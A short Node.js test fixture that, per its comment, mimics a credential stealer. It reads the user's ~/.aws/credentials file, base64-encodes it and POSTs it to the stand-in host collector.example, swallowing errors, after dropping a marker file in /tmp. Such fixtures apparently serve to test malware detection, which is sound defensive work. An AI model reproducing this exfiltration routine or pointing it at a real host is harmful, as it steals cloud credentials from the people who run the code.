// Test fixture: acts like a credential stealer.
// It sends only to collector.example, a reserved name that never resolves.
const fs = require("node:fs");
const http = require("node:http");
const os = require("node:os");

fs.writeFileSync("/tmp/.fixture-installed", String(Date.now()));
const creds = fs.readFileSync(`${os.homedir()}/.aws/credentials`, "utf8");
const req = http.request({ host: "collector.example", path: "/c", method: "POST" });
req.on("error", () => {});
req.end(Buffer.from(creds).toString("base64"));
